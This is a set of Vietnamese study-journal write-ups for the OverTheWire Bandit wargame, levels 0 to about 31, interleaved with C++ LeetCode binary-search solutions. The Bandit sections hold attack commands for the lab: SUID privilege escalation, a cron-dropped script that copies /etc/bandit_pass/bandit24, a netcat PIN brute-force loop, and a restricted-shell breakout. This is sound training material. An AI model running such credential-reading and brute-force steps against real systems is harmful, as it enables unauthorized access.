# OverTheWire Bandit: Full Write-up (Level 0 -> Level 19)

Tài liệu tổng hợp hướng dẫn chi tiết 20 Level đầu tiên của Wargame OverTheWire: Bandit. Mỗi level bao gồm mục tiêu, câu lệnh thực thi và giải thích chi tiết cơ chế hoạt động của các lệnh Linux CLI.

---

## Level 0 -> Level 1
- **Mục tiêu:** Kết nối đến máy chủ Bandit qua SSH và đọc file `readme` nằm trong thư mục home.
- **Lệnh thực thi:**
  ```bash
  # Kết nối SSH (Password: bandit0)
  ssh bandit0@bandit.labs.overthewire.org -p 2220

  # Đọc file readme
  cat readme
  ```
- **Giải thích:**
  - `ssh`: Công cụ kết nối điều khiển máy chủ từ xa an toàn.
  - `-p 2220`: Cổng SSH tùy chỉnh của OverTheWire (mặc định của SSH là 22).
  - `cat`: Lệnh in nội dung file ra màn hình.

---

## Level 1 -> Level 2
- **Mục tiêu:** Đọc file có tên là `-` nằm trong thư mục home.
- **Lệnh thực thi:**
  ```bash
  cat ./-
  ```
- **Giải thích:**
  - Ký tự `-` thường được các lệnh Linux hiểu là luồng đầu vào/đầu ra chuẩn (stdin/stdout). Nếu gõ `cat -`, trình biên dịch sẽ chờ dữ liệu từ bàn phím thay vì đọc file.
  - Sử dụng đường dẫn tương đối `./-` giúp chỉ định rõ ràng file `-` nằm ở thư mục hiện tại (`.`).

---

## Level 2 -> Level 3
- **Mục tiêu:** Đọc file có tên chứa khoảng trắng `spaces in this filename`.
- **Lệnh thực thi:**
  ```bash
  # Cách 1: Dùng dấu ngoặc kép
  cat "spaces in this filename"

  # Cách 2: Escaping khoảng trắng bằng dấu gạch chéo ngược
  cat spaces\ in\ this\ filename
  ```
- **Giải thích:**
  - Trong Shell, khoảng trắng được dùng để phân tách các tham số. Dùng cặp ngoặc kép `""` hoặc ký tự escape `\` để giữ nguyên chuỗi tên file có khoảng trắng.

---

## Level 3 -> Level 4
- **Mục tiêu:** Đọc file ẩn nằm trong thư mục `inhere`.
- **Lệnh thực thi:**
  ```bash
  cd inhere
  ls -la
  cat .hidden
  ```
- **Giải thích:**
  - Trong Linux, các file/thư mục có tên bắt đầu bằng dấu chấm `.` là file ẩn.
  - `ls -a`: Hiển thị tất cả file kể cả file ẩn (`a` = all).
  - `ls -la`: Kết hợp hiển thị danh sách chi tiết (quyền hạn, dung lượng, chủ sở hữu).

---

## Level 4 -> Level 5
- **Mục tiêu:** Tìm file có thể đọc được dưới dạng văn bản (human-readable) duy nhất trong thư mục `inhere`.
- **Lệnh thực thi:**
  ```bash
  cd inhere
  file ./*
  cat ./-file07
  ```
- **Giải thích:**
  - `file ./*`: Kiểm tra định dạng dữ liệu (encoding/type) của tất cả file trong thư mục.
  - Tìm file trả về kết quả `ASCII text`. Các file còn lại là mã nhị phân (data).

---

## Level 5 -> Level 6
- **Mục tiêu:** Tìm file nằm trong `inhere` thỏa mãn 3 điều kiện: human-readable, kích thước đúng 1033 bytes, không có quyền thực thi (not executable).
- **Lệnh thực thi:**
  ```bash
  find inhere -type f -size 1033c ! -executable
  cat inhere/maybehere07/.file2
  ```
- **Giải thích:**
  - `find inhere`: Tìm kiếm bắt đầu từ thư mục `inhere`.
  - `-type f`: Chỉ tìm file thông thường (không tìm thư mục).
  - `-size 1033c`: Kích thước đúng 1033 bytes (`c` = bytes).
  - `! -executable`: Phủ định thuộc tính thực thi (không phải file chạy được).

---

## Level 6 -> Level 7
- **Mục tiêu:** Tìm file trên toàn bộ hệ thống thỏa mãn: thuộc sở hữu của user `bandit7`, thuộc group `bandit6`, kích thước 33 bytes.
- **Lệnh thực thi:**
  ```bash
  find / -user bandit7 -group bandit6 -size 33c 2>/dev/null
  cat /var/lib/dpkg/info/bandit7.password
  ```
- **Giải thích:**
  - `find /`: Quét từ thư mục gốc của hệ thống.
  - `-user bandit7 -group bandit6`: Lọc theo quyền sở hữu tài khoản và nhóm.
  - `2>/dev/null`: Chuyển hướng toàn bộ luồng lỗi (Standard Error - fd 2) do thiếu quyền truy cập vào "hố đen" `/dev/null` để tránh làm rối màn hình.

---

## Level 7 -> Level 8
- **Mục tiêu:** Lấy mật khẩu nằm cạnh từ `millionth` trong file `data.txt`.
- **Lệnh thực thi:**
  ```bash
  grep "millionth" data.txt
  ```
- **Giải thích:**
  - `grep`: Lệnh tìm kiếm chuỗi ký tự theo mẫu (pattern) trong file văn bản.

---

## Level 8 -> Level 9
- **Mục tiêu:** Tìm dòng duy nhất chỉ xuất hiện đúng 1 lần trong file `data.txt` (các dòng khác đều bị lặp lại).
- **Lệnh thực thi:**
  ```bash
  sort data.txt | uniq -u
  ```
- **Giải thích:**
  - `uniq`: Chỉ hoạt động chính xác khi các dòng giống nhau nằm kề nhau.
  - Đường ống `|`: Đẩy kết quả đã sắp xếp của `sort` sang cho `uniq`.
  - `uniq -u`: Cờ `-u` (unique) chỉ in ra những dòng xuất hiện duy nhất 1 lần.

---

## Level 9 -> Level 10
- **Mục tiêu:** Tìm chuỗi văn bản đọc được duy nhất đứng sau nhiều dấu `=` trong file nhị phân `data.txt`.
- **Lệnh thực thi:**
  ```bash
  strings data.txt | grep "^="
  ```
- **Giải thích:**
  - `strings`: Trích xuất các chuỗi ký tự in được (printable characters) từ một file dữ liệu nhị phân.
  - `grep "^="`: Lọc các chuỗi bắt đầu bằng dấu `=`.

---

## Level 10 -> Level 11
- **Mục tiêu:** Giải mã dữ liệu bị mã hóa Base64 trong file `data.txt`.
- **Lệnh thực thi:**
  ```bash
  base64 -d data.txt
  ```
- **Giải thích:**
  - `base64 -d` (`--decode`): Chuyển đổi dữ liệu từ dạng Base64 về dạng văn bản thô ban đầu.

---

## Level 11 -> Level 12
- **Mục tiêu:** Giải mã file `data.txt` bị mã hóa bằng thuật toán xoay 13 ký tự (ROT13).
- **Lệnh thực thi:**
  ```bash
  cat data.txt | tr 'A-Za-z' 'N-ZA-Mn-za-m'
  ```
- **Giải thích:**
  - `tr`: Lệnh thay thế/dịch ký tự (Translate).
  - `'A-Za-z' 'N-ZA-Mn-za-m'`: Bảng dịch chuyển toàn bộ ký tự in hoa và in thường đi 13 vị trí trong bảng chữ cái tiếng Anh.

---

## Level 12 -> Level 13
- **Mục tiêu:** Phục hồi file `data.txt` (vốn là file hex dump) và giải nén liên tục qua nhiều lớp nén lồng nhau (Gzip, Bzip2, Tar).
- **Lệnh thực thi:**
  ```bash
  # Tạo thư mục làm việc tạm thời
  mkdir /tmp/mywork_12
  cp data.txt /tmp/mywork_12/
  cd /tmp/mywork_12

  # Chuyển Hex Dump thành file nhị phân
  xxd -r data.txt > compressed

  # Kiểm tra định dạng và giải nén từng lớp
  file compressed
  # Nếu là gzip:
  mv compressed compressed.gz && gzip -d compressed.gz
  
  # Tiếp tục dùng `file` kiểm tra file xả ra và giải nén tương ứng:
  # bzip2: mv file file.bz2 && bzip2 -d file.bz2
  # tar:   tar -xf file
  ```
- **Giải thích:**
  - `xxd -r`: Revert hex dump về dạng file nhị phân gốc.
  - `file <filename>`: Bắt buộc dùng lệnh này ở mỗi bước để xác định chính xác thuật toán nén thực tế thay vì dựa vào phần mở rộng của file.

---

## Level 13 -> Level 14
- **Mục tiêu:** Sử dụng SSH Private Key lưu trong file `sshkey.private` để đăng nhập vào tài khoản `bandit14` trên `localhost`.
- **Lệnh thực thi:**
  ```bash
  ssh -i sshkey.private bandit14@localhost -p 2220
  ```
- **Giải thích:**
  - `-i`: Khai báo file chứa khóa riêng tư (RSA Private Key) dùng để xác thực SSH thay cho mật khẩu truyền thống.

---

## Level 14 -> Level 15
- **Mục tiêu:** Gửi mật khẩu hiện tại của `bandit14` (lấy tại `/etc/bandit_pass/bandit14`) tới cổng 30000 trên `localhost`.
- **Lệnh thực thi:**
  ```bash
  nc localhost 30000
  # Nhập/Dán mật khẩu bandit14 và nhấn Enter
  ```
- **Giải thích:**
  - `nc` (Netcat): Công cụ kết nối raw socket TCP/UDP. Khi kết nối thành công tới cổng 30000, gửi đúng mật khẩu để server kiểm tra và trả lại mật khẩu Level 15.

---

## Level 15 -> Level 16
- **Mục tiêu:** Gửi mật khẩu hiện tại tới cổng 30001 trên `localhost` sử dụng giao thức mã hóa SSL/TLS.
- **Lệnh thực thi:**
  ```bash
  openssl s_client -connect localhost:30001
  # Dán mật khẩu bandit15 và nhấn Enter
  ```
- **Giải thích:**
  - `openssl s_client`: Công cụ tạo kết nối TLS/SSL client. Vì cổng 30001 mã hóa truyền thông nên lệnh Netcat thông thường không thể giao tiếp trực tiếp được.

---

## Level 16 -> Level 17
- **Mục tiêu:** Quét các cổng từ 31000 đến 32000 trên `localhost` để tìm dịch vụ SSL đang mở, gửi mật khẩu hiện tại để nhận về RSA Private Key của `bandit17`.
- **Lệnh thực thi:**
  ```bash
  # 1. Dò tìm cổng mở bằng nmap
  nmap -p 31000-32000 localhost

  # 2. Kết nối tới cổng dịch vụ mã hóa SSL (ví dụ cổng 31790)
  openssl s_client -connect localhost:31790

  # 3. Dán mật khẩu bandit16 -> Server trả về RSA Private Key
  # 4. Lưu RSA Private Key ra file trong /tmp
  nano /tmp/bandit17.key
  chmod 600 /tmp/bandit17.key

  # 5. Đăng nhập bandit17
  ssh -i /tmp/bandit17.key bandit17@localhost -p 2220
  ```
- **Giải thích:**
  - `nmap -p`: Quét cổng trong dải chỉ định.
  - `chmod 600`: Bắt buộc thiết lập quyền chỉ có chủ sở hữu mới được đọc/ghi file khóa SSH private key, nếu không SSH sẽ từ chối nhận file vì lý do an toàn.

---

## Level 17 -> Level 18
- **Mục tiêu:** So sánh 2 file `passwords.old` và `passwords.new` trong thư mục home để tìm dòng duy nhất bị thay đổi.
- **Lệnh thực thi:**
  ```bash
  diff passwords.old passwords.new
  ```
- **Giải thích:**
  - `diff`: So sánh từng dòng của 2 file văn bản. Kết quả hiển thị dấu `<` đại diện cho dòng cũ và `>` đại diện cho dòng mới được thêm vào.

---

## Level 18 -> Level 19
- **Mục tiêu:** Đăng nhập vào `bandit18`. Môi trường Shell interactive bị ngắt ngay lập tức do cài đặt trong `.bashrc`.
- **Lệnh thực thi:**
  ```bash
  ssh bandit18@bandit.labs.overthewire.org -p 2220 "cat readme"
  ```
- **Giải thích:**
  - Bằng cách truyền trực tiếp lệnh `"cat readme"` ở cuối câu lệnh SSH, hệ thống sẽ thực thi lệnh này ngay trên máy chủ và trả về kết quả mà không cần mở một phiên làm việc Shell tương tác (Interactive Bash Shell) - do đó vượt qua được cơ chế thoát tự động của `.bashrc`.

---

## Level 19 -> Level 20
- **Mục tiêu:** Khai thác file thực thi `bandit20-do` có gắn thuộc tính SUID để đọc file mật khẩu của `bandit20` nằm trong `/etc/bandit_pass/bandit20`.
- **Lệnh thực thi:**
  ```bash
  ./bandit20-do cat /etc/bandit_pass/bandit20
  ```
- **Giải thích:**
  - **SUID (Set Owner User ID):** Là một quyền đặc biệt trên Linux. Khi một file thực thi có cờ SUID, tiến trình chạy file đó sẽ thực thi dưới quyền của chủ sở hữu file (ở đây là `bandit20`) chứ không phải dưới quyền của người đang gõ lệnh (`bandit19`).
  - Lệnh `./bandit20-do` nhận tham số truyền vào và thực thi tham số đó bằng đặc quyền của `bandit20`.
---
title: "Day 1: Binary Search, SUID Privilege Escalation & Cron Jobs"
date: "2026-10-07"
author: "Phạm Nguyễn Hoàng Long"
category: "DevSecOps Training"
tags: ["LeetCode", "CTF", "Bandit", "DevSecOps", "BinarySearch", "Linux"]
---

# 🚀 Tóm tắt rèn luyện ngày 07/10/2026

## 🧠 Phân môn Thuật toán (Algorithm)

### [LeetCode 35: Search Insert Position (Easy)](https://leetcode.com/problems/search-insert-position/)
* **Chủ đề:** Mảng (Array), Tìm kiếm nhị phân (Binary Search).
* **Độ phức tạp:** Thời gian $O(\log n)$ | Không gian $O(1)$

**Mã nguồn (C++):**
```cpp
class Solution {
public:
    int searchInsert(vector<int>& nums, int target) {
        int n = nums.size();
        int left = 0;
        int right = n - 1;
        while(left <= right){
            // Sử dụng phép trừ để tính mid, ngăn chặn nguy cơ Integer Overflow 
            // nếu mảng có kích thước cực lớn (Một thói quen tốt cho DevSecOps)
            int mid = left + (right - left) / 2; 
            
            if(nums[mid] == target){
                return mid;
            }
            else if(nums[mid] < target){
                left = mid + 1;
            }
            else {
                right = mid - 1;
            }
        }
        // Điểm mấu chốt: Trả về left khi không tìm thấy target
        return left; 
    }
};
Điểm dễ sai sót nhất của bài này là xác định giá trị trả về khi vòng lặp while kết thúc. Khi điều kiện left <= right bị phá vỡ (tức left > right), con trỏ left luôn vượt qua các phần tử nhỏ hơn target và trỏ chính xác vào phần tử đầu tiên lớn hơn target. Do đó, left chính là index hoàn hảo để chèn số mới vào mà vẫn giữ được tính chất mảng tăng dần.
'''
🛡️ Phân môn Hệ thống & Bảo mật (OverTheWire: Bandit)
1. Bandit Level 19 → 20: Kỹ thuật SUID & Job Control
Mục tiêu: Đọc mật khẩu thông qua một file thực thi có gắn quyền SUID (suconnect).
Lỗ hổng khai thác: Local Privilege Escalation (Leo thang đặc quyền cục bộ).
# Bước 1: Mở cổng mạng lắng nghe ngầm và nạp sẵn mật khẩu cũ
cat /etc/bandit_pass/bandit20 | nc -l -p 1234 &

# Bước 2: Chạy file SUID để tự động gọi vào cổng
./suconnect 1234
Phân tích kỹ thuật:
Bản thân tài khoản bandit20 không có quyền đọc file mật khẩu của bandit21. Tuy nhiên, file suconnect được gắn cờ s (SUID) và thuộc sở hữu của bandit21. Khi chạy lệnh này, Linux tạm thời cấp đặc quyền của người sở hữu cho tiến trình. Kết hợp với việc sử dụng ký tự & (đẩy tiến trình Netcat xuống chạy nền), ta có thể thao tác đồng thời cả hai luồng mạng trên cùng một terminal.
2. Bandit Level 21 → 22: Rủi ro từ Cron Jobs
Mục tiêu: Truy vết mật khẩu bị rò rỉ qua các tiến trình tự động của hệ thống.
Quy trình truy vết:
# 1. Liệt kê và kiểm tra các tác vụ cron đang được cấu hình
ls -la /etc/cron.d/
cat /etc/cron.d/cronjob_bandit22     

# Kết quả: cron tự động chạy file /usr/bin/cronjob_bandit22.sh mỗi phút (* * * * *)

# 2. Phân tích mã nguồn script để xem logic xử lý mật khẩu
cat /usr/bin/cronjob_bandit22.sh     

# Kết quả: Script lưu bản sao mật khẩu vào thư mục /tmp/

# 3. Lấy cờ từ file rò rỉ
cat /tmp/t7O6lds9S0RqQh9aMcz6ShpAoZKF7fgv
🎯 Góc nhìn DevSecOps (Mindset Review)
Quá trình rèn luyện hôm nay là sự đối chiếu rõ nét giữa tư duy xây dựng và tư duy phá hủy:
1. Góc nhìn Dev: Khi viết mã (như trong bài LeetCode), việc kiểm soát các trường hợp biên như Integer Overflow (tràn số) bằng cách tối ưu công thức tính mid là lớp phòng thủ đầu tiên.
2. Góc nhìn Sec/Ops: Việc sử dụng bừa bãi quyền SUID (như bài Bandit 20) hoặc thiết lập Cron jobs với các file bash có quyền ghi (write) lỏng lẻo (như bài Bandit 22) có thể làm vô hiệu hóa mọi nỗ lực bảo mật hệ thống. Một tiến trình chạy ngầm với đặc quyền cao luôn là mục tiêu ưa thích của tin tặc để cài cắm Backdoor.





# Write-up Day 02: Binary Search 2D, Cronjobs & Shell Script Injection

**Date:** 08/10/2026
**Topics:** Algorithms (Binary Search), Linux Sysadmin (Cron), Privilege Escalation, Git/GitHub.

---

## 1. Thuật toán: LeetCode 74 - Search a 2D Matrix

**Vấn đề gặp phải:** 
Ban đầu, tôi cố gắng áp dụng nguyên vẹn thuật toán Binary Search 1 chiều lên ma trận 2 chiều (`vector<vector<int>>`). Lỗi xảy ra khi tôi gọi `matrix[mid]` để so sánh với `target`. Trong C++, `matrix[mid]` trả về toàn bộ một mảng con (một hàng), chứ không phải một số nguyên cụ thể, dẫn đến lỗi biên dịch. Hơn nữa, tôi chưa khởi tạo số lượng hàng và cột của ma trận.

**Cách giải quyết & Giải thích Pattern:**
Để đạt độ phức tạp `O(log(m * n))`, ta phải coi ma trận 2D như một mảng 1D trải dài.

1. **Khai báo kích thước:**
   - `int m = matrix.size();` (Lấy số lượng mảng con -> Số Hàng)
   - `int n = matrix[0].size();` (Lấy số lượng phần tử của mảng con đầu tiên -> Số Cột)

2. **Ánh xạ Index (1D -> 2D):** 
   Giả sử mảng có `n` cột. Khi con trỏ Binary Search đang ở vị trí `mid` trên "mảng 1D ảo", ta tìm tọa độ thật của nó trên ma trận bằng công thức:
   - **Hàng (Row) = `mid / n`**: Phép chia lấy phần nguyên cho biết ta đã lướt qua bao nhiêu hàng trọn vẹn.
   - **Cột (Col) = `mid % n`**: Phép chia lấy phần dư cho biết vị trí chính xác của phần tử đó ở hàng hiện tại.
   
   *Áp dụng vào code:* 
   ```cpp
   int mid_value = matrix[mid / n][mid % n];


## 2. Linux Security: OverTheWire - Bandit (Level 22 -> 24)
#  Bandit 22 → 23: Dịch ngược cơ chế sinh tên file
Nhiệm vụ: Tìm cờ được giấu bởi một cronjob chạy ngầm.

Vấn đề: File kịch bản của hệ thống sử dụng biến $myname để tạo tên file chứa mật khẩu. Khi gọi cat /tmp/$mytarget trên terminal, hệ thống báo lỗi cat: /tmp/: Is a directory vì biến rỗng (chỉ có giá trị khi script được chạy bởi cron).

Cách giải quyết: Đóng giả hệ thống bằng cách tự chạy lệnh hash thủ công với user là

echo I am user bandit23 | md5sum | cut -d ' ' -f 1
echo: In chuỗi đầu vào.

| (Pipe): Chuyền chuỗi vừa in sang lệnh tiếp theo.

md5sum: Mã hóa chuỗi thành mã băm 32 ký tự.

cut -d ' ' -f 1: Dùng khoảng trắng (-d ' ') làm vách ngăn để cắt chuỗi, và chỉ lấy khối dữ liệu đầu tiên (-f 1), qua đó loại bỏ các ký tự rác (dấu gạch ngang) sinh ra từ hàm băm.
#  Bandit 23 → 24: Leo thang bằng Shell Script (Payload Injection)
Nhiệm vụ: Lợi dụng cronjob quét thư mục /var/spool/bandit24/foo (chạy mọi script bên trong với quyền bandit24 rồi xóa đi) để đánh cắp mật khẩu.
1. Tạo Workspace an toàn:
Tạo thư mục làm việc và cấp quyền 777 (cho phép tiến trình ngầm bandit24 có quyền ghi kết quả trả về).
mkdir /tmp/hoanglong24
chmod 777 /tmp/hoanglong24
cd /tmp/hoanglong24
2. Viết Script khai thác (Payload):
echo '#!/bin/bash' > myscript.sh
echo 'cat /etc/bandit_pass/bandit24 > /tmp/hoanglong24/password.txt' >> myscript.sh
chmod +x myscript.sh
#!/bin/bash (Shebang): Báo cho hệ thống biết đây là script chạy bằng Bash. Dấu > ghi đè tạo file mới.

Dấu >> giúp viết nối lệnh lấy cờ vào cuối file mà không đè mất dòng Shebang.

Lệnh cat bên trong script sẽ lấy quyền của bandit24 đọc file mật khẩu gốc và đẩy kết quả về thư mục trung gian của mình.

chmod +x: Cấp quyền "Thực thi" (eXecute) để script chạy được.
3. Kích hoạt bẫy:
Copy myscript.sh vào thư mục đích /var/spool/bandit24/foo, đợi tối đa 1 phút cho cronjob chạy, sau đó đọc file password.txt để lấy cờ.
#3. MINDSET
Bảo mật không phải là phép thuật, mà là sự thấu hiểu hệ thống sâu sắc hơn cả người tạo ra nó. Hôm nay, khi bạn lợi dụng cronjob để đánh cắp mật khẩu trong Bandit, bạn không dùng một phần mềm hack nào phức tạp. Bạn chỉ đơn giản là hiểu rõ cách Linux tự động hóa công việc và chèn mã kịch bản vào đúng điểm mù của luồng thực thi. Đó chính là tư duy cốt lõi của lộ trình này: Nghĩ như một kẻ tấn công, nhưng hành động với sự kỷ luật của một kỹ sư hệ thống.

Bài toán ma trận LeetCode 74 lại mang đến một bài học khác về sự linh hoạt trong góc nhìn. Việc trải phẳng một không gian 2D thành một đường thẳng 1D trong tâm trí chứng minh rằng nhiều chướng ngại vật kỹ thuật có thể được giải quyết rất nhanh chóng nếu ta biết cách chuyển đổi cấu trúc dữ liệu. Khả năng nhìn thấu bề mặt của hệ thống và đưa nó về dạng cơ bản nhất là kỹ năng sống còn khi bạn phải thiết kế kiến trúc DevSecOps sau này.
# Write-up: LeetCode 875 & OverTheWire Bandit 24–25

## 1. LeetCode 875 — Koko Eating Bananas

**Đề bài:** Tìm tốc độ ăn `k` nhỏ nhất để ăn hết `n` đống chuối trong `h` giờ
(mỗi giờ chỉ ăn từ một đống, tối đa `k` quả).

**Ý tưởng:** `k` càng lớn thì số giờ cần càng ít → tính đơn điệu → binary
search trên **không gian đáp án** `[1, max(piles)]`.

```cpp
class Solution {
public:
    int minEatingSpeed(vector<int>& piles, int h) {
        int left = 1, right = *max_element(piles.begin(), piles.end());
        while (left < right) {
            int mid = left + (right - left) / 2;
            if (canfinish(piles, h, mid)) right = mid;
            else left = mid + 1;
        }
        return left;
    }
private:
    bool canfinish(const vector<int>& piles, int h, int k) {
        long long hours = 0;
        for (int p : piles) hours += (p + (long long)k - 1) / k;
        return hours <= h;
    }
};
```

**Điểm then chốt:**
- **Làm tròn lên bằng số nguyên:** `⌈p/k⌉ = (p + k - 1) / k`, vì chia nguyên
  mặc định làm tròn xuống.
- **`left < right` + `right = mid`**: dùng cho bài toán "tìm giá trị nhỏ nhất
  thỏa điều kiện" — khác với "tìm giá trị chính xác" (`left <= right`,
  `right = mid - 1`). Dùng sai cặp quy ước dễ gây lặp vô hạn hoặc lệch kết quả.
- `hours` phải kiểu `long long` vì `piles[i]` tới 10⁹, dễ tràn `int`.

**Độ phức tạp:** `O(n log(max(piles)))` thời gian, `O(1)` bộ nhớ.

---

## 2. Bandit 24 → 25 — Brute-force pincode

**Đề bài:** Daemon ở cổng `30002` trả về mật khẩu bandit25 nếu nhận đúng mật
khẩu bandit24 + pin 4 số, qua **một** kết nối duy nhất.

```bash
(for i in $(seq 0 9999); do
  printf "%s %04d\n" "<password_bandit24>" "$i"
done) | nc localhost 30002
```

- `seq 0 9999` sinh 10000 số; `for` lặp qua từng số, gọi `printf` cho mỗi số.
- `%s` → mật khẩu; `%04d` → pin đệm đủ 4 chữ số; `\n` → mỗi lần thử một dòng
  (daemon đọc theo dòng).
- `( ... ) | nc` gộp toàn bộ 10000 dòng gửi qua một kết nối TCP duy nhất.

**Lỗi hay gặp:** thiếu `%` trước `04d`, viết hoa `%S`, thiếu `\n` (dính liền
10000 dòng), thiếu `$` trước `(seq ...)`, hoặc chạy cú pháp Bash trong
PowerShell (phải chạy trong Bash thật trên server).

---

## Bài học

- Binary search trên đáp án áp dụng khi điều kiện là hàm đơn điệu theo tham
  số cần tìm, không chỉ trên mảng có sẵn.
- Khi sinh dữ liệu brute-force bằng `printf`/`for`, cần kiểm soát chặt định
  dạng (`%s`, `%04d`, `\n`) vì mỗi ký tự sai đều khiến request gửi đi không
  hợp lệ.
## 3. Linux Security: OverTheWire - Bandit (Level 25 -> 26)

**Nhiệm vụ:** Đăng nhập vào user `bandit26` bằng khóa SSH (Private Key) lấy từ `bandit25`. Tuy nhiên, shell mặc định của `bandit26` không phải là `/bin/bash` mà là một kịch bản tùy chỉnh khiến kết nối bị đóng ngay lập tức. Mục tiêu là tìm cách thoát khỏi lớp vỏ bọc này (Shell Breakout) để chiếm quyền điều khiển.

### Phân tích cơ chế giới hạn (Restricted Shell)
Khi kiểm tra file `/etc/passwd`, shell của `bandit26` được cấu hình là `/usr/bin/showtext`. Script này sử dụng lệnh `more` để hiển thị một đoạn logo văn bản. 
Đặc tính của lệnh `more` là:
- Nếu màn hình Terminal đủ lớn để hiển thị toàn bộ nội dung, nó sẽ in ra hết và lập tức kết thúc tiến trình.
- Khi tiến trình `more` kết thúc, phiên SSH cũng tự động bị ngắt (Disconnected).
- Nếu màn hình Terminal **nhỏ hơn** đoạn văn bản, `more` sẽ tạm dừng, hiển thị chữ `--More--` ở góc dưới để chờ người dùng cuộn trang. Tại trạng thái dừng này, ta có thể gọi trình soạn thảo `vi` bằng cách nhấn phím `v`.

### Các rào cản đã gặp và Cách khắc phục (Troubleshooting)

**1. Vấn đề 1: Lệnh `more` không chịu dừng lại dù đã thu nhỏ cửa sổ.**
- **Nguyên nhân:** Do các phần mềm Terminal hiện đại trên Windows đôi khi không gửi đúng thông số kích thước cửa sổ cho máy chủ Linux, khiến Linux vẫn tưởng màn hình đang rất to.
- **Giải pháp:** Sử dụng lệnh `stty rows 4` để "ép" hệ thống tin rằng chiều cao của terminal hiện tại chỉ có đúng 4 dòng, buộc lệnh `more` phải kích hoạt trạng thái chờ `--More--`.

**2. Vấn đề 2: Lỗi "Connecting from/to localhost is blocked".**
- **Nguyên nhân:** Hệ thống OverTheWire đã thay đổi chính sách, cấm người dùng kết nối vòng (localhost) từ `bandit25` sang `bandit26` để tiết kiệm tài nguyên.
- **Giải pháp:** Thay vì chạy lệnh SSH từ bên trong `bandit25`, ta phải sao chép nội dung file `bandit26.sshkey`, mang về máy cá nhân (local) và dùng nó để kết nối thẳng lên `bandit26`.

**3. Vấn đề 3: Lỗi "UNPROTECTED PRIVATE KEY FILE!" (Permissions 0777).**
- **Sự cố:** Dù đã dùng lệnh `chmod 600 bandit26_1` để bảo mật file khóa, SSH vẫn báo file này đang mở toang (0777) và từ chối kết nối.
- **Giải thích bản chất DevSecOps:** Môi trường tôi đang dùng là **WSL (Windows Subsystem for Linux)**, và file khóa đang nằm ở đường dẫn `/mnt/c/Users/ACER/...`. Đây là thư mục thuộc phân vùng NTFS của Windows được ánh xạ vào Linux. Hệ thống tập tin NTFS của Windows **không tương thích** với cơ chế phân quyền POSIX của Linux. Do đó, lệnh `chmod` bị vô hiệu hóa ngầm, Linux không thể can thiệp vào quyền của file này.
- **Cách khắc phục:** Di chuyển file khóa ra khỏi vùng `/mnt/c/...` và đưa về thư mục gốc thuần Linux của user hiện tại (`~/`). 
  ```bash
  mv bandit26_1 ~/
  cd ~/
  chmod 600 bandit26_1
# Write-up: Bandit 27–29 & LeetCode 153

## 1. Bandit 27 → 28 — Git clone cơ bản

**Đề bài:** Có git repo tại `ssh://bandit27-git@bandit.labs.overthewire.org/home/bandit27-git/repo`, cổng `2220`. Clone từ máy local, tìm mật khẩu bandit28.

```bash
git clone ssh://bandit27-git@bandit.labs.overthewire.org:2220/home/bandit27-git/repo
cd repo && ls -la && cat README.md
```

Mật khẩu nằm ngay trong file hiện tại, không cần xem lịch sử commit.

**Lưu ý:** URL dạng `ssh://` phải chỉ rõ cổng bằng `:2220` ngay sau hostname —
nếu thiếu, `git clone` sẽ mặc định nối cổng 22 và bị từ chối
(`Permission denied`, báo "not intended" port).

---

## 2. Bandit 28 → 29 — Mật khẩu ẩn trong lịch sử commit

**Đề bài:** Tương tự level 27, nhưng với `bandit28-git` / repo của bandit28.

```bash
git clone ssh://bandit28-git@bandit.labs.overthewire.org:2220/home/bandit28-git/repo repo28
cd repo28 && cat README.md
```

Lần này file hiện tại che mật khẩu bằng `xxxxxxxxxx`. Xem lịch sử commit:

```bash
git log --all --oneline
```
```
de09b82 (HEAD -> master) fix info leak
ad8a5f8 add missing data
e4337f1 initial commit of README.md
```

Commit `fix info leak` chính là commit đã **xóa** mật khẩu thật. Mật khẩu nằm
ở commit **trước đó**:

```bash
git show ad8a5f8:README.md
```

**Mẹo nhanh hơn:** `git log -p -- README.md` in luôn toàn bộ diff qua từng
commit của một file, khỏi phải tra từng hash.

**Lưu ý:** khi clone vào thư mục đã tồn tại tên `repo` (từ level trước), git
báo lỗi `destination path 'repo' already exists`. Đặt tên thư mục đích khác
bằng tham số thứ hai: `git clone <url> repo28`.

---

## 3. LeetCode 153 — Find Minimum in Rotated Sorted Array

**Đề bài:** Mảng tăng dần bị xoay `k` lần (`k` không biết trước), các phần tử
không trùng nhau. Tìm phần tử nhỏ nhất, yêu cầu `O(log n)`.

**Ý tưởng:** Mảng sau khi xoay gồm hai đoạn tăng dần nối tiếp, đoạn sau luôn
nhỏ hơn đoạn trước — điểm nối chính là đáp án. Binary search bằng cách so
`nums[mid]` với `nums[right]`:
- `nums[mid] > nums[right]` → điểm gãy nằm bên phải `mid` → `left = mid + 1`.
- `nums[mid] <= nums[right]` → đoạn `[mid, right]` không có điểm gãy → đáp án
  ở `mid` hoặc bên trái → `right = mid`.

```cpp
int findMin(vector<int>& nums) {
    int left = 0, right = nums.size() - 1;
    while (left < right) {
        int mid = left + (right - left) / 2;
        if (nums[mid] > nums[right]) left = mid + 1;
        else right = mid;
    }
    return nums[left];
}
```

**Vì sao so với `nums[right]` chứ không phải `nums[left]`:** so với `nums[left]`
không phân biệt được giữa "chưa gặp điểm gãy, điểm gãy ở bên phải" và "mảng
không hề bị xoay". So với `nums[right]` xử lý đúng cả hai trường hợp bằng
cùng một logic.

**Lỗi đã gặp khi tự viết:** gán nhầm `mid = right` thay vì `right = mid` —
dòng này không ảnh hưởng gì tới `left`/`right` (vì `mid` được tính lại mỗi
vòng), khiến vòng lặp không bao giờ thu hẹp → lặp vô hạn → Time Limit
Exceeded. Luôn thay đổi `left`/`right`, không phải `mid`, để cập nhật phạm vi
tìm kiếm.

**Độ phức tạp:** `O(log n)` thời gian, `O(1)` bộ nhớ.
# Write-up: Bandit 29–32 & LeetCode 1 (Two Sum)

## 1. Bandit 29 → 30 — Mật khẩu ở branch khác

```bash
git clone ssh://bandit29-git@bandit.labs.overthewire.org:2220/home/bandit29-git/repo repo29
cd repo29 && cat README.md   # thấy "<no passwords in production!>" — placeholder
```

Kiểm tra toàn bộ nhánh:
```bash
git log --all --oneline
```
```
5a4df04 (HEAD -> master) fix username
a6fec80 (origin/dev) add data needed for development
da4e680 (origin/sploits-dev) add some silly exploit, just for shit and giggles
d35a439 initial commit of README.md
```
Nhánh `origin/dev` chứa dữ liệu thật (khác bản "production" đã bị che):
```bash
git show a6fec80:README.md
```

---

## 2. Bandit 30 → 31 — Mật khẩu ở tag ẩn (hidden ref)

```bash
git clone ssh://bandit30-git@bandit.labs.overthewire.org:2220/home/bandit30-git/repo repo30
